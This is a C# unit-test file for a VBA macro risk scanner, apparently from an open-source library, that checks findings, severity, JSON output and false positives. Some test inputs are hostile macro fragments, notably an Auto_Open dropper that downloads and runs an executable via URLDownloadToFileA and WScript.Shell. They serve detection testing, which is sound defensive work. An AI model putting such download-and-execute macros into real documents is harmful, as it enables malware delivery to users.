// Copyright (c) PowerSharp contributors. Licensed under the MIT license.

using System.Text.Json;
using PowerSharp.Testing;
using PowerSharp.Vba;
using PowerSharp.Vba.Risk;

namespace PowerSharp.Tests.Vba.Risk;

/// <summary>
/// Tests of the macro risk report and its summary (T33.08.03, FR-VBA-168, TR-VBA-006): the counts per category, the highest severity,
/// the auto-exec-with-capability flag, the JSON contract and the false-positive budget over a corpus of ordinary macros. The expected
/// counts and rule identifiers are worked out by hand from the sources and from the rule list of <c>docs/vba/macro-rules.md</c>.
/// </summary>
[TestClass]
public sealed class MacroRiskReportTests
{
    private const string EmptyReportJson =
        "{\"notice\":\"This report is a heuristic static scan of macro source text. It is not a malware verdict and it is not exhaustive: "
        + "a finding does not prove that a macro is malicious, and the absence of findings does not prove that it is safe.\","
        + "\"ruleTableVersion\":1,\"modulesScanned\":0,\"isTruncated\":false,"
        + "\"summary\":{\"findingCount\":0,\"categoryCounts\":["
        + "{\"category\":\"autoExec\",\"count\":0},{\"category\":\"shellAndProcess\",\"count\":0},"
        + "{\"category\":\"networkAndDownload\",\"count\":0},{\"category\":\"dynamicCodeAndEvasion\",\"count\":0},"
        + "{\"category\":\"fileSystemAndRegistry\",\"count\":0},{\"category\":\"declare\",\"count\":0}],"
        + "\"highestSeverity\":null,\"autoExecWithCapability\":false},\"findings\":[]}";

    // Ordinary macros of the kind that presentation authors write: (name, module kind, source, the rules that are expected to report).
    // An entry with no rule must give no finding at all; an entry with rules gives exactly those findings, in any order of the list.
    private static readonly (string Name, VbaModuleKind Kind, string Source, string[] Expected)[] s_benignCorpus =
    [
        (
            "FormatSlides",
            VbaModuleKind.Standard,
            string.Join(
                "\r\n",
                "Option Explicit",
                "Sub FormatSlides()",
                "    Dim s As Slide",
                "    Dim text As String",
                "    text = \"Line one\" & Chr(13) & Chr(10) & \"Line two\"",
                "    For Each s In ActivePresentation.Slides",
                "        s.Shapes(1).TextFrame.TextRange.Text = \"Title \" & s.SlideIndex",
                "        s.FollowMasterBackground = msoTrue",
                "    Next s",
                "    MsgBox \"Done: \" & text",
                "End Sub"),
            []),
        (
            "ExportSlides",
            VbaModuleKind.Standard,
            string.Join(
                "\r\n",
                "Option Explicit",
                "Sub ExportAllSlides()",
                "    Dim s As Slide",
                "    Dim folder As String",
                "    folder = ActivePresentation.Path & \"\\Export\\\"",
                "    If Dir(folder, vbDirectory) = \"\" Then MkDir folder",
                "    For Each s In ActivePresentation.Slides",
                "        s.Export folder & \"Slide\" & s.SlideIndex & \".png\", \"PNG\", 1280, 720",
                "    Next s",
                "End Sub"),
            []),
        (
            "ReplaceTextInShapes",
            VbaModuleKind.Standard,
            string.Join(
                "\r\n",
                "Function ReplaceInShapes(ByVal findText As String, ByVal newText As String) As Long",
                "    Dim sld As Slide, shp As Shape, hits As Long",
                "    For Each sld In ActivePresentation.Slides",
                "        For Each shp In sld.Shapes",
                "            If shp.HasTextFrame Then",
                "                If shp.TextFrame.HasText Then",
                "                    shp.TextFrame.TextRange.Replace FindWhat:=findText, ReplaceWhat:=newText",
                "                    hits = hits + 1",
                "                End If",
                "            End If",
                "        Next shp",
                "    Next sld",
                "    ReplaceInShapes = hits",
                "End Function"),
            []),
        (
            "DangerousWordsInCommentsAndStrings",
            VbaModuleKind.Standard,
            string.Join(
                "\r\n",
                "' Aligns every shape to the left margin. It does not call Shell or Kill.",
                "Sub AlignLeft()",
                "    Dim shp As Shape",
                "    Dim note As String",
                "    Dim ShellShape As Shape, killCount As Long, runCount As Long",
                "    note = \"Kill the draft, then Shell out\"   ' text only",
                "    Rem CreateObject(\"WScript.Shell\") is not used here",
                "    For Each shp In ActiveWindow.Selection.ShapeRange",
                "        shp.Left = 36",
                "        runCount = runCount + 1",
                "    Next shp",
                "End Sub"),
            []),
        (
            "LongSentenceLiteral",
            VbaModuleKind.Standard,
            string.Join(
                "\r\n",
                "Sub Disclaimer()",
                "    Dim t As String",
                "    t = \"This presentation was generated automatically; please review all slides before it is sent to customers.\"",
                "    ActivePresentation.Slides(1).Shapes(2).TextFrame.TextRange.Text = t",
                "End Sub"),
            []),
        (
            "StartSlideShow",
            VbaModuleKind.Standard,
            string.Join(
                "\r\n",
                "Sub StartShow()",
                "    With ActivePresentation.SlideShowSettings",
                "        .ShowType = ppShowTypeSpeaker",
                "        .Run",
                "    End With",
                "End Sub"),
            ["VBAR008"]),
        (
            "CallAnotherMacroByLiteralName",
            VbaModuleKind.Standard,
            string.Join(
                "\r\n",
                "Sub RefreshAll()",
                "    Application.Run \"Module1.RefreshCharts\"",
                "End Sub"),
            ["VBAR008"]),
        (
            "AuthorFromEnvironment",
            VbaModuleKind.Standard,
            string.Join(
                "\r\n",
                "Sub StampAuthor()",
                "    ActivePresentation.BuiltInDocumentProperties(\"Author\") = Environ(\"USERNAME\")",
                "End Sub"),
            ["VBAR020"]),
        (
            "AppendToLogFile",
            VbaModuleKind.Standard,
            string.Join(
                "\r\n",
                "Sub Log(ByVal message As String)",
                "    Dim f As Integer",
                "    f = FreeFile",
                "    Open ActivePresentation.Path & \"\\macro.log\" For Append As #f",
                "    Print #f, Now & \" \" & message",
                "    Close #f",
                "End Sub"),
            ["VBAR025"]),
        (
            "ApplicationEventsClass",
            VbaModuleKind.Class,
            string.Join(
                "\r\n",
                "Public WithEvents App As Application",
                "Private Sub App_SlideShowBegin(ByVal Wn As SlideShowWindow)",
                "    MsgBox \"Starting\"",
                "End Sub"),
            ["VBAR003"]),
        (
            "UserFormCode",
            VbaModuleKind.Designer,
            string.Join(
                "\r\n",
                "Private Sub UserForm_Activate()",
                "    Me.Caption = \"Pick a layout\"",
                "End Sub",
                "Private Sub CommandButton1_Click()",
                "    Unload Me",
                "End Sub"),
            []),
        (
            "SlideCodeBehindButton",
            VbaModuleKind.Document,
            string.Join(
                "\r\n",
                "Private Sub CommandButton1_Click()",
                "    ActivePresentation.SlideShowWindow.View.Next",
                "End Sub"),
            []),
        (
            "SleepDeclaration",
            VbaModuleKind.Standard,
            string.Join(
                "\r\n",
                "Private Declare PtrSafe Sub Sleep Lib \"kernel32\" (ByVal milliseconds As LongPtr)",
                "Sub Pause()",
                "    Sleep 250",
                "End Sub"),
            ["VBAR030"]),
    ];

    private static MacroRiskReport Report(string source, VbaModuleKind kind = VbaModuleKind.Standard)
    {
        return MacroRiskReport.Create(MacroScanner.ScanSource("M", kind, source, MacroRuleTable.Default));
    }

    private static string RepeatLine(string line, int count)
    {
        return string.Join("\r\n", Enumerable.Repeat(line, count));
    }

    private static string[] SortedRuleIds(MacroRiskReport report)
    {
        return [.. report.Findings.Select(f => f.RuleId).Order(StringComparer.Ordinal)];
    }

    /// <summary>
    /// The false-positive measure: the findings of an ordinary macro that its entry does not declare, as "rule@line" texts. A finding
    /// that the entry declares is expected and does not count; a declared finding that is missing counts as well, so that the declaration
    /// cannot drift from what the scan does.
    /// </summary>
    private static string[] Unexpected(MacroRiskReport report, string[] expected)
    {
        var remaining = new List<string>(expected);
        var unexpected = new List<string>();
        foreach (MacroFinding finding in report.Findings)
        {
            if (!remaining.Remove(finding.RuleId))
            {
                unexpected.Add(finding.RuleId + "@" + finding.Line);
            }
        }

        unexpected.AddRange(remaining.Select(rule => rule + " missing"));
        return [.. unexpected];
    }

    // ---- the summary

    [TestMethod]
    [Requirement("FR-VBA-168")]
    public void Summary_OfAProjectWithoutModulesIsEmpty()
    {
        var report = MacroRiskReport.Analyze(new VbaProject());

        Assert.IsEmpty(report.Findings);
        Assert.AreEqual(0, report.Summary.FindingCount);
        Assert.IsNull(report.Summary.HighestSeverity);
        Assert.IsFalse(report.Summary.AutoExecWithCapability);
        Assert.AreEqual(0, report.ModulesScanned);
        Assert.IsFalse(report.IsTruncated);
        Assert.AreEqual(MacroRuleTable.Default.Version, report.RuleTableVersion);
        Assert.AreEqual(MacroRiskReport.HeuristicNotice, report.Notice);
    }

    [TestMethod]
    [Requirement("FR-VBA-168")]
    public void Summary_ListsEveryCategoryInEnumerationOrderEvenWithoutFindings()
    {
        MacroRiskSummary summary = Report("x = 1").Summary;

        Assert.AreEqual(
            "AutoExec=0,ShellAndProcess=0,NetworkAndDownload=0,DynamicCodeAndEvasion=0,FileSystemAndRegistry=0,Declare=0",
            string.Join(',', summary.CategoryCounts.Select(c => c.Category + "=" + c.Count)));
        foreach (MacroCategory category in Enum.GetValues<MacroCategory>())
        {
            Assert.AreEqual(0, summary.GetCount(category));
        }
    }

    [TestMethod]
    [Requirement("FR-VBA-168")]
    public void Summary_OfADropperCountsFindingsPerCategoryAndRatesTheHighestSeverity()
    {
        // Findings by hand: line 2 URLDownloadToFileA in a urlmon Declare (VBAR017 network, VBAR014 network, VBAR030 declare),
        // line 3 Auto_Open (VBAR001), line 5 WScript.Shell (VBAR005), line 6 URLDownloadToFileA call (VBAR014), line 7 .Run (VBAR008).
        string source = string.Join(
            "\r\n",
            "Option Explicit",
            "Private Declare PtrSafe Function URLDownloadToFileA Lib \"urlmon\" Alias \"URLDownloadToFileA\" (ByVal a As Long, ByVal u As String, ByVal f As String, ByVal r As Long, ByVal c As Long) As Long",
            "Sub Auto_Open()",
            "    Dim sh As Object",
            "    Set sh = CreateObject(\"WScript.Shell\")",
            "    URLDownloadToFileA 0, \"http://x/y.exe\", \"c:\\y.exe\", 0, 0",
            "    sh.Run \"c:\\y.exe\", 0",
            "End Sub");

        MacroRiskSummary summary = Report(source).Summary;

        Assert.AreEqual(7, summary.FindingCount);
        Assert.AreEqual(1, summary.GetCount(MacroCategory.AutoExec));
        Assert.AreEqual(2, summary.GetCount(MacroCategory.ShellAndProcess));
        Assert.AreEqual(3, summary.GetCount(MacroCategory.NetworkAndDownload));
        Assert.AreEqual(0, summary.GetCount(MacroCategory.DynamicCodeAndEvasion));
        Assert.AreEqual(0, summary.GetCount(MacroCategory.FileSystemAndRegistry));
        Assert.AreEqual(1, summary.GetCount(MacroCategory.Declare));
        Assert.AreEqual(summary.FindingCount, summary.CategoryCounts.Sum(c => c.Count));
        Assert.AreEqual(MacroSeverity.High, summary.HighestSeverity);
        Assert.IsTrue(summary.AutoExecWithCapability);
    }

    [TestMethod]
    [Requirement("FR-VBA-168")]
    public void Summary_TakesTheHighestSeverityOfTheFindings()
    {
        // VBAR008 .Run is Low, VBAR019 Eval is Medium, VBAR004 Shell is High.
        Assert.AreEqual(MacroSeverity.Low, Report("sh.Run \"x\"").Summary.HighestSeverity);
        Assert.AreEqual(MacroSeverity.Medium, Report("sh.Run \"x\"\r\nx = Eval(s)").Summary.HighestSeverity);
        Assert.AreEqual(MacroSeverity.High, Report("sh.Run \"x\"\r\nx = Eval(s)\r\nShell \"c\"").Summary.HighestSeverity);
    }

    [TestMethod]
    [Requirement("FR-VBA-168")]
    public void Flag_IsFalseForAnEntryPointWithoutACapability()
    {
        MacroRiskSummary summary = Report("Sub Auto_Open()\r\n    MsgBox \"Hello\"\r\nEnd Sub").Summary;

        Assert.AreEqual(1, summary.GetCount(MacroCategory.AutoExec));
        Assert.AreEqual(MacroSeverity.Medium, summary.HighestSeverity);
        Assert.IsFalse(summary.AutoExecWithCapability);
    }

    [TestMethod]
    [Requirement("FR-VBA-168")]
    public void Flag_IsFalseForACapabilityWithoutAnEntryPoint()
    {
        MacroRiskSummary summary = Report("Sub Convert()\r\n    Shell \"calc.exe\"\r\nEnd Sub").Summary;

        Assert.AreEqual(1, summary.FindingCount);
        Assert.AreEqual(MacroSeverity.High, summary.HighestSeverity);
        Assert.IsFalse(summary.AutoExecWithCapability);
    }

    [TestMethod]
    [Requirement("FR-VBA-168")]
    public void Flag_IsTrueForAnEntryPointWithAShellCallAndForAnEventHandlerWithAMediumCapability()
    {
        Assert.IsTrue(Report("Sub Auto_Open()\r\n    Shell \"calc.exe\"\r\nEnd Sub").Summary.AutoExecWithCapability);
        Assert.IsTrue(Report("Sub AutoExec()\r\n    x = Eval(s)\r\nEnd Sub").Summary.AutoExecWithCapability);
        Assert.IsTrue(
            Report("Private Sub Document_Open()\r\n    Set o = CreateObject(\"Outlook.Application\")\r\nEnd Sub", VbaModuleKind.Document)
                .Summary.AutoExecWithCapability);
    }

    [TestMethod]
    [Requirement("FR-VBA-168")]
    public void Flag_IgnoresCapabilitiesBelowMediumSeverity()
    {
        // .Run, Environ and Kill are Low (VBAR008, VBAR020, VBAR028): ordinary macros use them, so they do not make a capability.
        string source = "Sub Auto_Open()\r\n    sh.Run \"x\"\r\n    u = Environ(\"USERNAME\")\r\n    Kill f\r\nEnd Sub";

        MacroRiskSummary summary = Report(source).Summary;

        Assert.AreEqual(4, summary.FindingCount);
        Assert.AreEqual(MacroSeverity.Medium, summary.HighestSeverity);
        Assert.IsFalse(summary.AutoExecWithCapability);
    }

    [TestMethod]
    [Requirement("FR-VBA-168")]
    public void Flag_CombinesAnEntryPointAndACapabilityFromDifferentModules()
    {
        var project = new VbaProject();
        project.Modules.AddStandardModule("Entry").SourceCode = "Sub Auto_Open()\r\n    Helper\r\nEnd Sub\r\n";
        project.Modules.AddStandardModule("Helper").SourceCode = "Sub Helper()\r\n    Shell \"calc.exe\"\r\nEnd Sub\r\n";

        var report = MacroRiskReport.Analyze(project);

        Assert.AreEqual(2, report.ModulesScanned);
        Assert.AreEqual("Entry:VBAR001:1|Helper:VBAR004:2", string.Join('|', report.Findings.Select(f => f.ModuleName + ":" + f.RuleId + ":" + f.Line)));
        Assert.IsTrue(report.Summary.AutoExecWithCapability);
    }

    [TestMethod]
    [Requirement("FR-VBA-168")]
    public void Summary_OfATruncatedScanCountsTheFindingsThatWereFound()
    {
        MacroRiskReport report = Report(RepeatLine("Shell \"x\"", MacroScanner.MaxFindings + 1));

        Assert.IsTrue(report.IsTruncated);
        Assert.AreEqual(10_000, report.Findings.Count);
        Assert.AreEqual(10_000, report.Summary.FindingCount);
        Assert.AreEqual(10_000, report.Summary.GetCount(MacroCategory.ShellAndProcess));
        Assert.AreEqual(MacroSeverity.High, report.Summary.HighestSeverity);
    }

    [TestMethod]
    [Requirement("FR-VBA-168")]
    public void GetCount_RejectsACategoryThatIsNotDefined()
    {
        MacroRiskSummary summary = Report("x = 1").Summary;

        _ = Assert.ThrowsExactly<ArgumentOutOfRangeException>(() => summary.GetCount((MacroCategory)99));
        _ = Assert.ThrowsExactly<ArgumentOutOfRangeException>(() => summary.GetCount((MacroCategory)(-1)));
    }

    // ---- the report

    [TestMethod]
    [Requirement("FR-VBA-160")]
    public void Report_KeepsTheFindingsOfTheScanInOrder()
    {
        var project = new VbaProject();
        project.Modules.AddStandardModule("Module1").SourceCode = "Sub Auto_Open()\r\n    Shell \"a\"\r\nEnd Sub\r\n";
        project.Modules.AddClassModule("Events").SourceCode = "Sub App_Open()\r\nEnd Sub\r\n";
        MacroScanResult scan = MacroScanner.Scan(project);

        var report = MacroRiskReport.Create(scan);

        Assert.HasCount(scan.Findings.Count, report.Findings);
        Assert.AreEqual(3, report.Findings.Count);
        for (int i = 0; i < scan.Findings.Count; i++)
        {
            Assert.AreSame(scan.Findings[i], report.Findings[i]);
        }

        Assert.AreEqual(scan.RuleTableVersion, report.RuleTableVersion);
        Assert.AreEqual(scan.ModulesScanned, report.ModulesScanned);
        Assert.AreEqual(scan.IsTruncated, report.IsTruncated);
    }

    [TestMethod]
    [Requirement("FR-VBA-160")]
    public void Analyze_ScansTheProjectWithTheDefaultTableAndWithAGivenTable()
    {
        var project = new VbaProject();
        project.Modules.AddStandardModule("Module1").SourceCode = "Shell \"a\"\r\n";

        var viaDefault = MacroRiskReport.Analyze(project);
        var viaTable = MacroRiskReport.Analyze(project, MacroRuleTable.Default);

        Assert.AreEqual("VBAR004", Assert.ContainsSingle(viaDefault.Findings).RuleId);
        Assert.AreEqual(viaDefault.ToJson(), viaTable.ToJson());
    }

    [TestMethod]
    [Requirement("FR-VBA-170")]
    public void Analyze_AndCreate_RejectNullAndHonourCancellation()
    {
        var project = new VbaProject();
        project.Modules.AddStandardModule("Module1").SourceCode = "x = 1\r\n";
        using var cancelled = new CancellationTokenSource();
        cancelled.Cancel();

        _ = Assert.ThrowsExactly<ArgumentNullException>(() => MacroRiskReport.Analyze(null!));
        _ = Assert.ThrowsExactly<ArgumentNullException>(() => MacroRiskReport.Create(null!));
        _ = Assert.ThrowsExactly<OperationCanceledException>(() => MacroRiskReport.Analyze(project, null, cancelled.Token));
    }

    // ---- JSON

    [TestMethod]
    [Requirement("FR-VBA-168")]
    public void ToJson_OfAnEmptyReportIsTheExactContract()
    {
        Assert.AreEqual(EmptyReportJson, MacroRiskReport.Analyze(new VbaProject()).ToJson());
    }

    [TestMethod]
    [Requirement("FR-VBA-168")]
    public void ToJson_WritesSummaryAndFindingsWithCamelCaseNamesAndTokens()
    {
        string source = "Sub Auto_Open()\r\n    x = Shell(\"calc\")\r\nEnd Sub\r\nDeclare Function GetTickCount Lib \"kernel32\" () As Long";
        MacroRiskReport report = Report(source);

        using var document = JsonDocument.Parse(report.ToJson());
        JsonElement root = document.RootElement;

        Assert.AreEqual(
            "notice,ruleTableVersion,modulesScanned,isTruncated,summary,findings",
            string.Join(',', root.EnumerateObject().Select(p => p.Name)));
        Assert.AreEqual(MacroRiskReport.HeuristicNotice, root.GetProperty("notice").GetString());
        Assert.AreEqual(1, root.GetProperty("ruleTableVersion").GetInt32());
        Assert.AreEqual(1, root.GetProperty("modulesScanned").GetInt32());
        Assert.IsFalse(root.GetProperty("isTruncated").GetBoolean());

        JsonElement summary = root.GetProperty("summary");
        Assert.AreEqual("findingCount,categoryCounts,highestSeverity,autoExecWithCapability", string.Join(',', summary.EnumerateObject().Select(p => p.Name)));
        Assert.AreEqual(3, summary.GetProperty("findingCount").GetInt32());
        Assert.AreEqual("high", summary.GetProperty("highestSeverity").GetString());
        Assert.IsTrue(summary.GetProperty("autoExecWithCapability").GetBoolean());
        Assert.AreEqual(
            "autoExec=1,shellAndProcess=1,networkAndDownload=0,dynamicCodeAndEvasion=0,fileSystemAndRegistry=0,declare=1",
            string.Join(
                ',',
                summary.GetProperty("categoryCounts").EnumerateArray().Select(c => c.GetProperty("category").GetString() + "=" + c.GetProperty("count").GetInt32())));

        JsonElement[] findings = [.. root.GetProperty("findings").EnumerateArray()];
        Assert.HasCount(3, findings);
        Assert.AreEqual(
            "ruleId,category,severity,moduleName,line,matchedText,explanation,detail",
            string.Join(',', findings[0].EnumerateObject().Select(p => p.Name)));
        Assert.AreEqual("VBAR001", findings[0].GetProperty("ruleId").GetString());
        Assert.AreEqual("autoExec", findings[0].GetProperty("category").GetString());
        Assert.AreEqual("medium", findings[0].GetProperty("severity").GetString());
        Assert.AreEqual("M", findings[0].GetProperty("moduleName").GetString());
        Assert.AreEqual(1, findings[0].GetProperty("line").GetInt32());
        Assert.AreEqual("Sub Auto_Open", findings[0].GetProperty("matchedText").GetString());
        Assert.AreEqual(JsonValueKind.Null, findings[0].GetProperty("detail").ValueKind);
        Assert.AreEqual(MacroRuleTable.Default.Find("VBAR001")!.Explanation, findings[0].GetProperty("explanation").GetString());
        Assert.AreEqual("VBAR004", findings[1].GetProperty("ruleId").GetString());
        Assert.AreEqual("shellAndProcess", findings[1].GetProperty("category").GetString());
        Assert.AreEqual("high", findings[1].GetProperty("severity").GetString());
        Assert.AreEqual(2, findings[1].GetProperty("line").GetInt32());
        Assert.AreEqual("VBAR030", findings[2].GetProperty("ruleId").GetString());
        Assert.AreEqual("declare", findings[2].GetProperty("category").GetString());
        Assert.AreEqual("kernel32!GetTickCount", findings[2].GetProperty("detail").GetString());
        Assert.AreEqual(4, findings[2].GetProperty("line").GetInt32());
    }

    [TestMethod]
    [Requirement("FR-VBA-203")]
    public void ToJson_IsTheSameTextForTheSameProjectAndHasNoInsignificantWhiteSpace()
    {
        string source = "Sub Auto_Open()\r\n    Shell \"calc\"\r\nEnd Sub";

        string first = Report(source).ToJson();
        string second = Report(source).ToJson();

        Assert.AreEqual(first, second);
        Assert.IsFalse(first.Contains('\n', StringComparison.Ordinal));
        Assert.IsFalse(first.Contains("\": ", StringComparison.Ordinal));
    }

    [TestMethod]
    [Requirement("FR-VBA-183")]
    public void ToJson_EscapesMacroTextSoThatItStaysADataString()
    {
        // The matched text is macro source and holds quotes: it must come back as the same string and stay inside its JSON string.
        MacroRiskReport report = Report("Set sh = CreateObject(\"WScript.Shell\") ' note");

        string json = report.ToJson();
        using var document = JsonDocument.Parse(json);
        JsonElement finding = Assert.ContainsSingle(document.RootElement.GetProperty("findings").EnumerateArray());

        Assert.AreEqual("VBAR005", finding.GetProperty("ruleId").GetString());
        Assert.AreEqual("CreateObject(\"WScript.Shell\"", finding.GetProperty("matchedText").GetString());
        Assert.Contains("\"matchedText\":\"CreateObject(\\u0022WScript.Shell\\u0022\"", json);
    }

    // ---- the false-positive budget (TR-VBA-006)

    [TestMethod]
    [Requirement("TR-VBA-006")]
    public void FalsePositiveBudget_OrdinaryMacrosGiveNoFindingsBeyondTheDeclaredOnes()
    {
        var unexpected = new List<string>();
        foreach ((string name, VbaModuleKind kind, string source, string[] expected) in s_benignCorpus)
        {
            MacroRiskReport report = Report(source, kind);

            foreach (string item in Unexpected(report, expected))
            {
                unexpected.Add(name + ": " + item);
            }

            CollectionAssert.AreEqual(expected.Order(StringComparer.Ordinal).ToArray(), SortedRuleIds(report), name);
            Assert.IsFalse(report.Summary.AutoExecWithCapability, name);
        }

        Assert.IsEmpty(unexpected, string.Join("; ", unexpected));
    }

    [TestMethod]
    [Requirement("TR-VBA-006")]
    public void FalsePositiveBudget_CorpusCoversEveryModuleKindAndStaysSmall()
    {
        Assert.AreEqual(13, s_benignCorpus.Length);
        foreach (VbaModuleKind kind in Enum.GetValues<VbaModuleKind>())
        {
            Assert.IsTrue(s_benignCorpus.Any(e => e.Kind == kind), kind.ToString());
        }

        int declared = s_benignCorpus.Sum(e => e.Expected.Length);
        int cleanModules = s_benignCorpus.Count(e => e.Expected.Length == 0);

        // The declared findings are the Low and Medium ones that ordinary macros produce; most ordinary macros give none.
        Assert.AreEqual(6, declared);
        Assert.AreEqual(7, cleanModules);
        foreach ((string name, VbaModuleKind kind, string source, string[] expected) in s_benignCorpus)
        {
            MacroRiskReport report = Report(source, kind);
            Assert.IsTrue(
                report.Summary.HighestSeverity is null or <= MacroSeverity.Medium,
                name + " reached " + report.Summary.HighestSeverity);
        }
    }

    [TestMethod]
    [Requirement("TR-VBA-006")]
    public void FalsePositiveBudget_DetectsAFindingThatIsNotDeclared()
    {
        // The measure has teeth: a dropper declared as benign leaves its findings in the unexpected list.
        MacroRiskReport dropper = Report("Sub Auto_Open()\r\n    Shell \"calc.exe\"\r\nEnd Sub");

        Assert.AreEqual("VBAR001@1,VBAR004@2", string.Join(",", Unexpected(dropper, [])));
        Assert.AreEqual("VBAR009 missing", string.Join(",", Unexpected(dropper, ["VBAR001", "VBAR004", "VBAR009"])));
        Assert.IsEmpty(Unexpected(dropper, ["VBAR004", "VBAR001"]));
    }
}
